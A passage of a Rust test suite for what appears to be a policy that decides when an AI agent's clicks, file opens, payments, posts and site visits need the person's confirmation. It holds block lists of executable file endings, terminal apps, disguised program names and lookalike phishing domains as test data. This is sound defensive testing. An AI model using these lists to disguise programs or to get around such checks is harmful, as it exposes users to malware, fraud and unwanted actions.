        (MAC_FILES, "Taxes"),
        (MAC_FILES, "letter.txt Today at 10:00 3 KB Plain Text"),
        (WINDOWS_FILES, "letter.docx"),
        (WINDOWS_FILES, "photos 2026.7z"),
        (
            WINDOWS_FILES,
            "budget.xlsx 12/28/2026 10:00 AM Worksheet 12 KB",
        ),
    ];
    all_go(things.into_iter().flat_map(|(id, file)| {
        // What Return does in a group, nobody knows, whatever is selected.
        let ways = ways_to_open(id, file).into_iter();
        ways.filter(|(way, _)| !way.contains("in a group"))
    }));
    // The names of the ways themselves do not count either.
    let quiet = |case: Case| in_files(MAC_FILES, case.selected(&["install.command"]));
    let names = [
        "Open enclosing folder",
        "Open file location",
        "Show in folder",
        "Rename",
        "Copy",
        "Get info",
        "Properties",
        "Quick Look",
        "Compress",
    ];
    all_go(names.map(|name| (name.into(), quiet(press(Role::MenuItem, name)))));
    all_go([
        (
            "selects it".into(),
            quiet(press(Role::Row, "install.command")),
        ),
        (
            "shows it".into(),
            quiet(key("space", Role::Row, "install.command")),
        ),
        ("rename".into(), quiet(menu(&["File", "Rename"]))),
        (
            "gets its new name".into(),
            quiet(key("return", Role::TextField, "").holding("start.command")),
        ),
        (
            "moves into a folder".into(),
            quiet(drag(Role::Row, "install.command", Role::Row, "Tools")),
        ),
    ]);
}

#[test]
fn a_file_that_no_one_can_name_is_not_opened_without_a_question() {
    let open = || menu(&["File", "Open"]);
    all_need_an_order([
        (
            "no name".into(),
            in_files(MAC_FILES, open().selected(&[""])),
        ),
        (
            "one of several".into(),
            in_files(MAC_FILES, open().selected(&["letter.txt", ""])),
        ),
        // The end was cut off, and that is where the ending was.
        (
            "too long".into(),
            in_files(MAC_FILES, open().selected(&["Invoice of the year\u{2026}"])),
        ),
        // The menu took the focus from the list, so nobody saw what is selected there.
        (
            "nothing seen".into(),
            in_files(WINDOWS_FILES, press(Role::MenuItem, "Open")),
        ),
    ]);
    // In other apps this only opens a window for choosing something.
    all_go([
        ("text editor".into(), menu(&["File", "Open\u{2026}"])),
        ("key".into(), key("main o", Role::TextArea, "Note")),
    ]);
}

/// Windows hides the endings of files that it knows, so a downloaded program is only called "setup" there.
#[test]
fn on_windows_a_file_without_an_ending_asks_unless_the_system_knows_better() {
    for name in ["setup", "setup 1.2", "tool-v2.10", "Reader.x64", "My.Setup"] {
        // Whoever stands in the menu below "Open with" was asked on the way there.
        let ways = ways_to_open(WINDOWS_FILES, name).into_iter();
        all_need_an_order(ways.filter(|(way, _)| !way.contains("below Open With")));
    }
    let row = |case: Case| in_files(WINDOWS_FILES, case);
    all_go([
        (
            "folder".into(),
            row(double_click(Role::Row, "Taxes")).runs(false),
        ),
        (
            "folder, by key".into(),
            row(key("return", Role::Row, "Taxes"))
                .selected(&["Taxes"])
                .runs(false),
        ),
        (
            "folder, with its date".into(),
            row(key("return", Role::Row, "Taxes"))
                .selected(&["Taxes 12/28/2026 10:00 AM File folder"])
                .runs(false),
        ),
        ("only selected".into(), row(press(Role::Row, "setup"))),
        (
            "another app".into(),
            double_click(Role::Row, "Lunch").app("List", "list.exe"),
        ),
    ]);
    // The focus can be on another row than the one that opens.
    all_need_an_order([(
        "another row".into(),
        row(key("return", Role::Row, "Taxes"))
            .selected(&["Taxes", "setup"])
            .runs(false),
    )]);
}

#[test]
fn what_the_system_says_that_it_runs_asks_everywhere() {
    let ways = [
        ("double click", double_click(Role::Row, "Invoice.pdf")),
        ("Return", key("return", Role::Row, "Invoice.pdf")),
    ];
    for id in [
        MAC_FILES,
        WINDOWS_FILES,
        "com.example.mail",
        "com.microsoft.VSCode",
    ] {
        let ways = ways.clone();
        all_ask(ways.map(|(way, case)| (format!("{id}: {way}"), case.app("App", id).runs(true))));
        // It says nothing of what it opens.
        let beside_it = button("Open").row("Invoice.pdf").app("App", id).runs(true);
        all_need_an_order([(format!("{id}: a button beside it"), beside_it)]);
    }
}

/// The endings that start something, on both systems. For a while most of them opened without a question.
#[test]
fn every_kind_of_file_that_runs_something_asks() {
    let endings = "\
        lnk reg hta js jse vb vbs vbe ws wsf wsh scr com pif cpl msi msp msix msixbundle appx appinstaller appref-ms \
        application chm url iso img vhd vhdx docm dotm xlsm xltm xlam xll pptm ppsm msc inf jar jnlp bat cmd ps1 exe \
        settingcontent-ms diagcab rdp";
    let windows = endings.split_whitespace();
    all_ask(windows.map(|ending| {
        let file = format!("Invoice 4711.{ending}");
        let case = in_files(WINDOWS_FILES, double_click(Role::Row, &file));
        (file, case)
    }));
    let mac = "app command tool sh zsh scpt workflow pkg dmg iso webloc url inetloc shortcut terminal mobileconfig \
        prefpane saver jar py rb pl";
    all_ask(mac.split_whitespace().map(|ending| {
        let file = format!("Invoice.{ending}");
        let case = in_files(MAC_FILES, double_click(Role::Row, &file));
        (file, case)
    }));
}

/// The same letters stand at the end of websites and of names that people write about.
#[test]
fn a_website_or_a_word_is_not_taken_for_a_program() {
    let mail = |name: &str| double_click(Role::Row, name).app("Mail", "com.example.mail");
    all_go(
        [
            "Sam Lunch on Friday sam at example.com",
            "Node.js release notes",
            "News from example.com",
            "Report.pdf",
        ]
        .map(|name| (name.into(), mail(name))),
    );
    all_go([(
        "source code".into(),
        double_click(Role::Row, "main.js").app("Editor", "com.microsoft.VSCode"),
    )]);
    all_ask([(
        "an app on a button".into(),
        double_click(Role::Button, "Example.app"),
    )]);
    all_ask(
        [
            "invoice.js",
            "invoice.js 3 KB",
            "invoice.com 12 KB",
            "Your invoice.hta",
        ]
        .map(|name| (name.into(), mail(name))),
    );
}

/// "Open With" and a drop hand the file to an app where commands are run.
#[test]
fn a_file_is_not_handed_to_a_terminal() {
    let never = |id: &str, case: Case| {
        let case = in_files(id, case.selected(&["notes.txt"]));
        // For the person, this is a program that starts. "Open here" starts none of their files.
        assert!(!matches!(case.verdict(), Verdict::Never(_)), "{case:?}");
        let case = case.agent();
        assert!(
            matches!(case.verdict(), Verdict::Never(_)),
            "{case:?}\n{}",
            case.answer()
        );
    };
    for app in [
        "Terminal",
        "Terminal.app (default)",
        "iTerm",
        "Script Editor.app",
    ] {
        never(MAC_FILES, menu(&["File", "Open With", app]));
        never(MAC_FILES, press(Role::MenuItem, app));
        never(
            MAC_FILES,
            press(Role::MenuItem, &format!("Open with {app}")),
        );
        never(MAC_FILES, drag(Role::Row, "notes.txt", Role::Row, app));
    }
    never(
        WINDOWS_FILES,
        press(Role::MenuItem, "Open Windows PowerShell"),
    );
    never(WINDOWS_FILES, menu(&["File", "Open command prompt"]));
    for app in ["Windows Terminal", "PowerShell 7 (x64)", "Command Prompt"] {
        never(WINDOWS_FILES, menu(&["Open with", app]));
        never(WINDOWS_FILES, press(Role::MenuItem, app));
    }
    all_go([(
        "text editor".into(),
        in_files(
            MAC_FILES,
            menu(&["File", "Open With", "TextEdit.app (default)"]),
        )
        .selected(&["notes.txt"]),
    )]);
    // On a program, a drop starts it with the file.
    all_ask(["convert.bat", "Convert.app"].map(|name| {
        let case = drag(Role::Row, "notes.txt", Role::Row, name);
        (name.into(), in_files(WINDOWS_FILES, case))
    }));
}

#[test]
fn a_downloaded_program_is_not_opened_from_the_browser_without_a_question() {
    let list = ["Downloads", "setup.exe", "3.2 MB, done", "Show in folder"];
    let beside = |name: &str| button(name).on(SHOP).around(&list);
    all_ask(
        [
            "Open file",
            "Open",
            "Open now",
            "Always open files of this type",
        ]
        .map(|name| (name.into(), beside(name))),
    );
    all_ask([
        (
            "link".into(),
            press(Role::Link, "Open file")
                .on(SHOP)
                .around(&list)
                .agent(),
        ),
        (
            "text".into(),
            press(Role::Text, "Open file").on(SHOP).around(&list),
        ),
        (
            "row".into(),
            button("Open file").on(SHOP).row("setup.exe Open file"),
        ),
        ("the entry itself".into(), beside("setup.exe 3.2 MB")),
        (
            "recent".into(),
            menu(&["Apple", "Recent Items", "install.command"]),
        ),
        (
            "attachment".into(),
            button("setup.exe 3 MB").app("Mail", "com.example.mail"),
        ),
    ]);
    let letter = ["Downloads", "letter.pdf", "example.com", "Show in folder"];
    all_go([
        (
            "letter".into(),
            button("Open file").on(SHOP).around(&letter),
        ),
        (
            "letter beside a program".into(),
            button("Open file")
                .on(SHOP)
                .row("letter.pdf Open file")
                .around(&list),
        ),
        ("folder".into(), beside("Show in folder")),
        ("new tab".into(), beside("Open link in new tab")),
        // The page of a project shows its files.
        ("source".into(), press(Role::Link, "build.sh").on(SHOP)),
        (
            "source, as a row".into(),
            press(Role::Row, "main.js").on(SHOP),
        ),
        (
            "source, beside it".into(),
            button("Open pull request").on(SHOP).around(&["install.sh"]),
        ),
        ("download".into(), button("Download setup.exe").on(SHOP)),
        // A window for choosing a file shows all that are in the folder.
        (
            "choosing".into(),
            button("Open").on(SHOP).dialog(&[
                "Downloads",
                "photo.png",
                "setup.exe",
                "Cancel",
                "Open",
            ]),
        ),
    ]);
}

/// A yes to one file must not start another one with it.
#[test]
fn the_question_names_every_program_that_would_start() {
    let open = |files: &[&str]| {
        let case = in_files(MAC_FILES, menu(&["File", "Open"]).selected(files));
        match case.verdict() {
            Verdict::Ask(question) => question,
            _ => panic!("{files:?}: {}", case.answer()),
        }
    };
    let one = open(&["letter.txt", "install.command"]);
    assert_eq!(one.title, "Open \u{201c}install.command\u{201d}?");
    assert!(
        one.danger && one.about.contains("start a program"),
        "{one:?}"
    );
    let two = open(&["install.command", "letter.txt", "clean up.sh"]);
    assert_eq!(two.title, "Open: 2 items?");
    assert!(
        two.about.contains("install.command\nclean up.sh"),
        "{two:?}"
    );
    // Otherwise a long name could hide what it is.
    let long = format!("{}.command", "Invoice of December ".repeat(4));
    let one = open(&[&long]);
    assert!(one.about.contains(&long), "{one:?}");
    let one = open(&["install.command", ""]);
    assert!(one.about.contains("no name"), "{one:?}");
}

/// A slip with a filled-in field that does not say that it is a form.
fn on_a_slip(name: &str) -> (String, Case) {
    let texts = ["Team A to win", "Potential returns \u{20ac}95.00"];
    let case = button(name).on("https://sports.example.com/slip");
    (
        name.into(),
        case.around(&texts).fields(&[("Stake", "50.00")]),
    )
}

#[test]
fn whatever_stakes_or_gives_money_asks() {
    let names = "\
        Place bet, Place a bet, Place \u{20ac}50 bet, Place my first bet, Bet now, Bet, Bet 50, Confirm bet, Double the bet, \
        Wager, Place trade, Confirm trade, Execute trade, Trade now, Open position, Raise bid, Submit bid, Increase stake, \
        Stake now, Spin, Pledge, Pledge 25, Confirm pledge, Contribute, Contribute now, Make a donation, Complete donation, \
        Give now, Give monthly, Leave a tip, Support this project, Back this project, Sponsor, Recharge, Recharge now, Top-up, \
        Add credits, Load money, Fund account, Settle up, Cashout, Prepay, Refund, Issue refund, Launch campaign, \
        Start campaign, Launch ad, Boost post, Boost this post, Promote post, Hire now, Lease, Lend now, Borrow, \
        Become a member, Start subscription, Activate plan, Extend rental, Extend my stay, Switch plan, Instant book, Rebook, \
        Accept loan, Take loan, Get this loan, Extend loan, Release funds, Release payment, Confirm exchange, Exchange now, \
        Convert currency, Convert to cash, Raise, Raise 50, Double down, All in, Play for real money, Tip driver, \
        Tip your host, Chip in, Fund this project, Back project, Become a backer, Become a sponsor, Boost, Endorse";
    all_ask(names.split(',').map(str::trim).map(on_a_slip));
    all_ask(names.split(',').map(str::trim).map(|name| {
        let (name, case) = on_a_slip(name);
        (name, case.after_reading().agent())
    }));
    let app = |case: Case| case.app("Bets", "com.example.bets");
    let field = || key("return", Role::TextField, "Stake").holding("50.00");
    all_ask([
        ("in an app".into(), app(button("Place bet"))),
        ("a key".into(), app(key("space", Role::Button, "Place bet"))),
        ("the menu".into(), app(menu(&["Bets", "Place bet"]))),
        ("Return".into(), app(field().presses("Place bet"))),
        ("a text".into(), press(Role::Text, "Place bet").on(SHOP)),
    ]);
}

#[test]
fn whatever_posts_signs_or_books_asks() {
    let names = "\
        Schedule post, Schedule the post, Schedule message, Schedule tweet, Turn in, Turn it in, Hand in, Enroll, Enroll now, \
        Enrol, Final submit, Cast vote, Cast your vote, Nominate, Announce, Add friend, Apply for this job, Sign here, \
        Sign now, Sign contract, Sign the agreement, Sign this petition, Click to sign, Adopt and sign, E-sign, Countersign, \
        Certify, File taxes, File a claim, File complaint, E-file, Schedule appointment, Schedule a visit, Schedule pickup, \
        Make an appointment, Make a reservation, Confirm appointment, Confirm delivery, Reschedule, Save my spot, \
        Accept contract, Confirm contract, Accept the lease, Accept agreement, Accept delivery";
    all_ask(names.split(',').map(str::trim).map(on_a_slip));
}

#[test]
fn whatever_ends_a_contract_asks() {
    let names = "\
        End contract, Terminate contract, Stop membership, Quit membership, Leave plan, End lease, End my service, \
        Give notice, Unenroll, Discontinue service, Don\u{2019}t renew, Stop renewal, Turn off auto-renew, \
        Pause membership, \
        Suspend subscription, Resign";
    all_ask(names.split(',').map(str::trim).map(on_a_slip));
    all_ask([(
        "switch".into(),
        press(Role::Switch, "Auto-renewal").on(SHOP),
    )]);
}

/// "Create issue" opens a form, or sends the one that is filled in.
#[test]
fn a_name_that_can_open_a_form_or_send_it_asks_once_something_is_written() {
    let names = [
        "Schedule",
        "Schedule for later",
        "Create post",
        "Create issue",
        "Add a review",
        "Start discussion",
        "Create topic",
        "Update comment",
        "Finish",
    ];
    let places: [fn(Case) -> Case; 2] = [
        |case| case.on("https://forum.example.org/new"),
        |case| case.app("Forum", "com.example.forum"),
    ];
    for place in places {
        let written = [("Title", "Broken door"), ("Text", "It does not close")];
        all_ask(names.map(|name| (name.into(), place(button(name)).fields(&written))));
        let nothing = [("Title", ""), ("Search the forum", "door")];
        all_go(names.map(|name| (name.into(), place(button(name)).fields(&nothing))));
        all_go(names.map(|name| (name.into(), place(button(name)))));
    }
}

#[test]
fn an_address_on_a_form_counts_as_written() {
    let form = button("Create listing").on(SHOP);
    all_ask([(
        "address".into(),
        form.fields(&[("Address", "Main Street 5")]),
    )]);
}

#[test]
fn an_answer_is_not_posted_unseen_from_any_app() {
    const TEXT: &str = "We will pay you the full sum tomorrow";
    let names = [
        "Comment",
        "Add comment",
        "Reply",
        "Reply all",
        "Forward",
        "Chat",
    ];
    let app = |case: Case| case.app("Tickets", "com.example.tickets");
    for role in [Role::Button, Role::Link, Role::Group, Role::Other] {
        let write = |name: &str| app(press(role, name)).fields(&[("Add a comment", TEXT)]);
        all_ask(names.map(|name| (name.into(), write(name))));
        all_ask(names.map(|name| (name.into(), write(name).agent().after_reading())));
    }
    let shown = app(button("Comment")).fields(&[("Add a comment", TEXT)]);
    let Verdict::Ask(question) = shown.verdict() else {
        panic!("{}", shown.answer());
    };
    assert!(question.about.contains(TEXT), "{question:?}");
    // A page can call anything a text.
    let text = press(Role::Text, "Reply").on(SHOP);
    all_ask([("text".into(), text.fields(&[("Your answer", TEXT)]))]);
}

#[test]
fn an_answer_that_only_opens_does_not_ask() {
    let mail = |name| button(name).app("Mail", "com.example.mail");
    let list = ["From: Sam", "Lunch?", "Reply", "Reply All", "Forward"];
    for name in ["Reply", "Reply All", "Forward", "Comment", "Chat"] {
        all_go([
            (name.into(), mail(name).around(&list)),
            (name.into(), mail(name).fields(&[("Reply", "  ")])),
            (name.into(), mail(name).fields(&[("Search mail", "lunch")])),
        ]);
    }
    let text = [("", "Dear Sam, the plan is done.")];
    let write = button("Comment").app("Texts", "com.microsoft.Word");
    all_go([("beside a document".into(), write.fields(&text))]);
    let back = button("Forward").app("Pages", "com.example.reader");
    let back = back.fields(&[("Page", "12")]);
    let mut back_and_forward = back.clone();
    back_and_forward.target.around.push("Back".into());
    all_go([("to the next page".into(), back_and_forward)]);
}

#[test]
fn a_sign_for_and_is_read_like_the_word() {
    let names = "\
        Preview and post, Print and submit, Close and remove, Attach and post, Certify and submit, Review and submit, \
        Sign and submit, Squash and merge, Archive and clear, Finish and submit, Review and sign, Check and place bet, \
        Preview and create account, Download and install, Export and reset, Star and follow";
    let signs = [
        " & ",
        "&",
        " + ",
        "+",
        " \u{ff06} ",
        " \u{fe60} ",
        " \u{ff0b} ",
        " &\u{200b} ",
    ];
    let form = "https://forms.example.org/";
    for name in names.split(',').map(str::trim) {
        let press = |name: &str| button(name).on(form);
        all_ask([(name.into(), press(name))]);
        all_ask(signs.map(|sign| {
            let name = name.replace(" and ", sign);
            (name.clone(), press(&name))
        }));
        let sign = name.replace("and", "&");
        all_ask([
            (
                "in a form".into(),
                press(&sign).certain().fields(&[("Name", "Sam")]),
            ),
            (
                "in an app".into(),
                button(&sign).app("Forms", "com.example.forms"),
            ),
            ("in the menu".into(), menu(&["File", &sign])),
        ]);
    }
}

#[test]
fn a_place_for_dropping_files_asks_in_an_app_too() {
    let zones = [
        "Drag and drop a document",
        "Drag & drop your ID",
        "Drop files",
    ];
    all_ask(zones.map(|zone| {
        let case = drag(Role::Row, "passport.pdf", Role::Group, zone);
        (zone.into(), case.app("Forms", "com.example.forms"))
    }));
}

#[test]
fn a_letter_that_nobody_sees_does_not_hide_a_program() {
    let names = [
        "setup.e\u{200b}xe",
        "install.comm\u{ad}and",
        "setup.exe\u{a0}",
    ];
    all_ask(names.map(|name| {
        (
            name.into(),
            in_files(MAC_FILES, double_click(Role::Row, name)),
        )
    }));
}

/// In a chat app, on a page, and as an entry in the menu or the list of an app.
fn everywhere(names: &str) -> Vec<(String, Case)> {
    let places: [fn(&str) -> Case; 4] = [
        |name| button(name).app("Chat", "com.example.chat"),
        |name| button(name).on("https://trips.example.com/bookings/12"),
        |name| press(Role::MenuItem, name).app("Chat", "com.example.chat"),
        |name| press(Role::Link, name).on("https://trips.example.com/bookings/12"),
    ];
    let names = names.split(',').map(str::trim);
    names
        .flat_map(|name| places.map(|place| (name.to_owned(), place(name))))
        .collect()
}

/// Everybody sees it, and only somebody else can bring the person back.
#[test]
fn whoever_leaves_or_ends_something_with_others_is_asked() {
    let names = "\
        Exit group, Exit the group, Exit this group, Exit chat, Exit channel, Exit community, Exit meeting, Exit call, \
        Exit conversation, Quit group, Leave group, Leave this group, Leave family, Leave room, Leave space, Leave workspace, \
        Leave organization, Leave community, Leave project, Leave event, Leave class, Leave course, \
        Leave this conversation, Leave game, End, End now, End for all, End for everyone, End meeting for all, End chat, \
        End session, End conversation, End live video, End livestream, End broadcast, End event, End poll, End class, \
        End ride, \
        End trip, End auction, End listing, End test, Finish test, Finish attempt, Disconnect call, \
        Step down, Step down as admin, Forfeit, Surrender, Unmatch, Opt out, Opt-out, Stop all emails, \
        Take me off this list, Close with comment, Close issue, Close pull request, Close ticket, Close poll, Not going";
    all_ask(everywhere(names));
    // The others stay in the call, and it reaches nobody who is not there already.
    all_need_an_order(everywhere("Hangup, Hang up"));
    let dialog = |name| {
        let texts = ["Exit \u{201c}Family\u{201d}?", "Cancel", name];
        button(name).app("Chat", "com.example.chat").dialog(&texts)
    };
    all_ask(["Exit group", "Exit"].map(|name| (format!("dialog: {name}"), dialog(name))));
    // The panel of a chat shows its commands as rows.
    let row = |name| press(Role::Row, name).app("Chat", "com.example.chat");
    all_ask(["Exit group", "Leave group", "Voice call"].map(|name| (name.into(), row(name))));
    let quit = |text| button("Quit").dialog(&[text, "Cancel", "Quit"]);
    all_need_an_order([(
        "quit".into(),
        quit("Do you want to quit? 3 downloads will stop."),
    )]);
}

#[test]
fn whatever_rings_or_reaches_somebody_asks() {
    let names = "\
        Voice call, Voice chat, Video chat, Start call, Start a call, Start group call, Group call, Phone call, Make a call, \
        Place call, Conference call, Start huddle, Start meeting, Start instant meeting, Meet now, Ring, Redial, \
        Transfer call, Emergency call, Emergency SOS, SOS, Upvote, Downvote, Nudge, Poke, Remind everyone, \
        Accept friend request, Accept all requests, Accept connection, Accept proposal, Dispute, Dispute transaction, \
        Raise dispute, Complete registration, Complete sign up, Finish signing up, Complete application, List for sale";
    all_ask(everywhere(names));
}

/// A name can say with a noun what the lists say with a verb.
#[test]
fn whatever_confirms_that_something_ends_or_goes_away_asks() {
    let names = "\
        Confirm cancellation, Complete cancellation, Finalize cancellation, Continue cancellation, Proceed with cancellation, \
        Confirm termination, Confirm resignation, Confirm deletion, Confirm removal, Confirm file deletion, Schedule deletion, \
        Start account deletion, Confirm deactivation, Confirm closure, Close this account, Close your account, Void invoice, \
        Confirm ride, Confirm trip, Confirm subscription, Confirm renewal, Confirm registration, Confirm submission, \
        Confirm attendance, Confirm seats, Confirm changes, Confirm flight change, Confirm new date, Confirm exit, \
        Confirm the handover, Log me out, Sign me out";
    all_ask(everywhere(names));
    let yes = [
        "Yes, exit",
        "Yes, I want to leave",
        "Yes, end it",
        "Yes, close my account",
    ];
    all_ask(yes.map(|name| (name.into(), button(name).on(SHOP))));
}

#[test]
fn whatever_moves_money_or_makes_something_public_asks() {
    let names = "\
        Transfer to Sam, Transfer 500, Transfer domain, Transfer tickets, Transfer shares, Transfer balance, \
        Transfer admin rights, Initiate transfer, Start transfer, Confirm withdrawal, Retry payment, Try payment again, \
        Process payment, Schedule payment, Proceed with payment, Charge, Charge card, Settle payment, Settle dues, \
        Repay loan, Remit, Payout, Resubscribe, Reactivate, Reactivate subscription, Make repository public, \
        Make this public, Change to public, Set to public, Go public, Make live, Push live, Roll out, Start rollout, \
        Release now, Release to everyone, Start sharing, Start live video, Start livestream, Start broadcast, \
        Turn on link sharing, Crosspost, Cross-post, Add to your story, Make group admin, Make me host, Assign as owner";
    all_ask(everywhere(names));
}

/// The same words in names that end, move and confirm nothing.
#[test]
fn names_beside_the_ones_that_leave_or_confirm_do_not_ask() {
    let names = "\
        Exit full screen, Exit preview, Exit editing, Exit slideshow, Exit fullscreen, Close, Close chat, Close window, \
        Close tab, \
        Close sidebar, Close menu, Close thread, Close account menu, Confirm selection, Confirm choice, Confirm address, \
        Confirm location, \
        Confirm date, Confirm payment method, Confirm delivery address, Transfer history, Transfer files, Transfer status, \
        Payout history, \
        Calls, Call history, Meeting notes, New meeting notes, Start chat, Start new chat, Start timer, End date, Cancelled, \
        Cancellation policy, Free cancellation, Charging, Ring size, Ring tone, Public profile, Start live captions, \
        Release notes, Dispute details, Session details";
    all_go(everywhere(names));
}

/// "Exit group?" with the way out "Don't send" would leave a person wondering what they say no to.
#[test]
fn the_way_out_fits_the_name_on_the_button() {
    for (name, no) in [
        ("Exit group", "Don\u{2019}t exit"),
        ("Leave group", "Don\u{2019}t leave"),
        ("End meeting", "Don\u{2019}t end"),
        ("Call Sam", "Don\u{2019}t call"),
        ("Voice call", "Don\u{2019}t do it"),
        ("Transfer domain", "Don\u{2019}t transfer"),
        ("Resign", "Don\u{2019}t resign"),
        ("Confirm cancellation", "Don\u{2019}t cancel it"),
        ("Send message to everyone", "Don\u{2019}t send"),
    ] {
        let Verdict::Ask(question) = button(name).verdict() else {
            panic!("{name}: {}", button(name).answer())
        };
        assert_eq!(question.no, no, "{name}");
    }
}

#[test]
fn a_site_called_by_its_name_opens_and_one_that_only_looks_like_it_asks() {
    let opens = |address: &str, words: &str| {
        (
            format!("{address}: {words}"),
            open(address).after_reading().said(words),
        )
    };
    let said = "open Example and look for red shoes";
    all_go([
        opens("https://www.example.com/", said),
        opens("https://example.co.in/", said),
        opens("https://example.in", "Go to example, please"),
        opens("https://www.example.com/", "look for red shoes on Example"),
        opens("https://www.example.com/", "open the Example website"),
        opens("https://www.example.com/", "open example dot com"),
        opens(
            "https://www.bluemug.com/",
            "open blue mug and look for a mug",
        ),
        // With nothing but words of the request
        opens("https://www.example.com/search?q=red+shoes", said),
        opens("https://www.example.com/s?k=red%20shoes", said),
        opens(
            "https://example.com/search?q=red+shoes",
            "open example.com and look for red shoes",
        ),
    ]);
    all_need_an_order([
        opens("https://example.evil.org/", said),
        opens("https://example-login.com/", said),
        opens("https://examplelogin.com/", "open Example login"),
        opens("https://examplesupport.com/", "open example support"),
        opens("https://login.example.com/", said),
        opens("https://example.com.evil.org/", said),
        opens("https://example.evil/", said),
        opens("https://xn--exmple-cua.com/", said),
        opens("https://www.example.com/buy", said),
        opens("https://www.example.com/?d=4711", said),
        opens("https://www.example.com/search?q=4711", said),
        opens("https://www.example.com/search?q=rEd+shoes", said),
        opens("https://www.example.com/search?q=red+shoes&id=4711", said),
        opens("https://www.example.com/4711/search?q=red+shoes", said),
        opens("https://www.example.com/search?q=red+shoes#4711", said),
        opens("https://www.example.com/", "never open Example"),
        opens("https://www.example.com/", "tell Sam about the example"),
        opens("https://example.org/", "open example.com"),
        opens("https://example.org/", "open example dot com"),
        opens("https://ab.com/", "open ab"),
        opens("https://www.open.com/", "open the open file"),
        opens("https://shop.com/", "open the shop"),
        opens("https://mail.com/", "open mail"),
        opens("https://sunday.com/", "remind me on Sunday"),
    ]);
    // A card number goes only where the person wrote the whole address.
    let secret = |words: &str| {
        let case = typing(Role::TextField, "Card number", "4711").on("https://www.example.com/");
        case.said(words).secret()
    };
    assert_eq!(
        secret("open Example and pay with my card").answer(),
        "ask: Fill in your own data in www.example.com?"
    );
    let agreed = |address: &str| {
        open(address)
            .after_reading()
            .said(said)
            .agreed("shop.example.org")
    };
    assert_eq!(
        agreed("https://shop.example.org/search?q=red+shoes").answer(),
        "go"
    );
    all_need_an_order([(
        "other words".into(),
        agreed("https://shop.example.org/search?q=blue+shoes"),
    )]);
}

#[test]
fn words_of_order_and_time_do_not_take_back_a_name() {
    let site = |words: &str| {
        (
            words.to_owned(),
            open("https://example.com").after_reading().said(words),
        )
    };
    all_go([
        site("first open example.com, then look for red shoes"),
        site("check on example.com if my train is late"),
        site("open example.com when you are done"),
        site("after that open example.com"),
    ]);
    all_need_an_order([
        site("stay away, never open example.com"),
        site("look for it, but not on example.com"),
        site("use another one instead of example.com"),
    ]);
    let note = |words: &str| {
        let case = typing(Role::TextArea, "", "Dear Sam").app("Notes", "com.example.notes");
        (
            words.to_owned(),
            case.after_reading_in("example.com").said(words),
        )
    };
    all_go([note("read this and after that write it into Notes")]);
    all_need_an_order([note("read this and do not write it into Notes")]);
    // For somebody's own data and for sending, a doubt is still a doubt.
    let secret = typing(Role::TextField, "Card number", "4711").on("https://example.com/");
    let secret = secret
        .said("maybe pay with my card on example.com")
        .secret();
    all_need_an_order([("secret".into(), secret)]);
}

/// In India a PIN code is what the post calls its six digits.
#[test]
fn a_postal_code_is_no_password_and_a_pin_stays_one() {
    let field = |name: &str| {
        let case = typing(Role::TextField, name, "600001").on("https://shop.example.com/address");
        (
            name.to_owned(),
            case.said("fill in my address, pin code 600001"),
        )
    };
    all_go(
        [
            "PIN code",
            "Pincode",
            "Pin Code*",
            "Area PIN code",
            "Enter delivery pincode",
            "6 digit PIN code",
            "PIN code (required)",
        ]
        .map(field),
    );
    all_need_an_order(
        [
            "PIN",
            "PIN:",
            "UPI PIN",
            "Card PIN",
            "Card PIN code",
            "Enter your ATM PIN code",
            "SIM PIN code",
            "4 digit PIN code",
            "Enter your PIN code",
            "New PIN code",
            "PIN code or password",
            "Confirm PIN",
            "Code PIN",
        ]
        .map(field),
    );
}

/// The rules know only English words, so they cannot tell what an "OK" below such a text does.
#[test]
fn a_page_that_asks_in_another_language_asks() {
    let warns = "\u{92f}\u{939} \u{92b}\u{93c}\u{93e}\u{907}\u{932} \u{939}\u{91f}\u{93e}\u{908} \u{91c}\u{93e}\u{90f}\u{917}\u{940}";
    let names = ["OK", "Done", "Next", "Save", "Open", "Apply"];
    let page = |name| button(name).on("https://example.com/files");
    all_ask(names.map(|name| (name.into(), page(name).dialog(&[warns, "Cancel", name]))));
    all_ask(names.map(|name| {
        (
            name.into(),
            page(name).around(&[warns, "Back", name]).certain(),
        )
    }));
    // What only looks like a dialog can be one. In a chat, others write in any letters, and an emoji stays an emoji.
    let near = |name| page(name).around(&[warns, name]);
    all_ask(["OK", "Done", "Next", "Apply"].map(|name| (name.into(), near(name))));
    all_go(["Emoji", "Attach", "Search"].map(|name| (name.into(), near(name))));
    let title = "\u{b95}\u{ba3}\u{bcd}\u{ba3}\u{bbe}\u{ba9}";
    all_go([
        (
            "title".into(),
            button("Next").on("https://video.example.com/"),
        ),
        (
            "link".into(),
            press(Role::Link, title).on("https://video.example.com/"),
        ),
        (
            "in English".into(),
            page("Done").dialog(&[
                &format!("Added \u{201c}{title}\u{201d} to your list"),
                "Done",
            ]),
        ),
    ]);
}

/// "badminton" has "admin" in it, and following a link changes nothing.
#[test]
fn only_what_can_change_an_account_asks_after_reading() {
    let page = |role, name: &str, address: &str| {
        let case = press(role, name).on(address).after_reading();
        (format!("{name} on {address}"), case)
    };
    let orders = "https://shop.example.com/account/orders";
    all_go([
        page(
            Role::Link,
            "Feather shuttlecocks",
            "https://shop.example.com/badminton",
        ),
        page(
            Role::Button,
            "Feather shuttlecocks",
            "https://shop.example.com/badminton",
        ),
        page(
            Role::Button,
            "Wide view",
            "https://example.com/accounting/guide",
        ),
        page(
            Role::Button,
            "Wide view",
            "https://example.com/news?from=/settings",
        ),
        page(Role::Link, "Track parcel", orders),
    ]);
    all_need_an_order([
        page(
            Role::Button,
            "Weekly summary",
            "https://example.com/settings/mail",
        ),
        page(
            Role::Switch,
            "Weekly summary",
            "https://example.com/account",
        ),
        page(
            Role::Button,
            "Weekly summary",
            "https://account.example.com/",
        ),
        page(
            Role::Button,
            "Weekly summary",
            "https://myaccount.example.com/",
        ),
        page(
            Role::Button,
            "Weekly summary",
            "https://example.com/en/account-settings.html",
        ),
        page(
            Role::Button,
            "Weekly summary",
            "https://example.com/admin?page=2",
        ),
    ]);
}

/// Shops call most of their pages like this, and a title only opens a page.
#[test]
fn a_long_link_that_reads_like_a_title_only_opens_a_page() {
    let on_page = |role, name: &str| {
        (
            name.to_owned(),
            press(role, name).on("https://search.example.com/"),
        )
    };
    let titles = [
        "Buy running shoes online at best prices in India",
        "Vote counting begins in five states on Monday",
        "Book flights to Goa from all major cities",
        "Report on the water levels in the north",
        "Order of the day in the new parliament",
        "Buy or rent: what is better in 2027?",
    ];
    for role in [Role::Link, Role::Heading, Role::Text] {
